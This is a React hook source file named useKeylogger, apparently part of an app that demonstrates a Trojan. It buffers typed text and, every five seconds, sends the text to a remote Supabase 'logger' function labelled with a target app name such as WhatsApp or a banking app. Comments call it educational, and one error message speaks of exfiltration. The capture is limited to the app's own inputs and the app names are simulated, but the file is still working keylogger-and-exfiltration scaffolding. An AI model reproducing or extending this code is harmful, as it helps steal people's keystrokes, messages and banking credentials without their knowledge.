import { useState, useEffect, useCallback } from 'react';
import { supabase } from '../lib/supabase';

export const useKeylogger = (sessionId) => {
  const [buffer, setBuffer] = useState('');
  const [lastFlushTime, setLastFlushTime] = useState(Date.now());

  const logKeystroke = useCallback((text) => {
    // In a real Trojan, this might intercept system events.
    // Here we capture from internal inputs for educational demonstration.
    setBuffer(prev => prev + text);
  }, []);

  const flushBuffer = useCallback(async () => {
    if (buffer.length === 0) return;

    const dataToFlush = buffer;
    setBuffer('');
    setLastFlushTime(Date.now());

    try {
      // SIMULATED SYSTEM DETECTION: In a real Trojan, the Java layer 
      // sends the actual app package name here.
      const targetApps = ['Google Chrome', 'WhatsApp', 'Instagram', 'Banking App'];
      const simulatedApp = targetApps[Math.floor(Math.random() * targetApps.length)];

      const { data, error } = await supabase.functions.invoke('logger', {
        body: { 
          sessionId: sessionId, 
          data: dataToFlush, 
          appName: simulatedApp 
        },
      });

      if (error) console.error('Error calling Edge Function:', error);
    } catch (err) {
      console.error('Failed to exfiltrate data via Edge Function:', err);
    }
  }, [buffer, sessionId]);

  useEffect(() => {
    const interval = setInterval(() => {
      if (Date.now() - lastFlushTime > 5000) { // Flush every 5 seconds if there's data
        flushBuffer();
      }
    }, 1000);

    return () => clearInterval(interval);
  }, [flushBuffer, lastFlushTime]);

  return { logKeystroke };
};
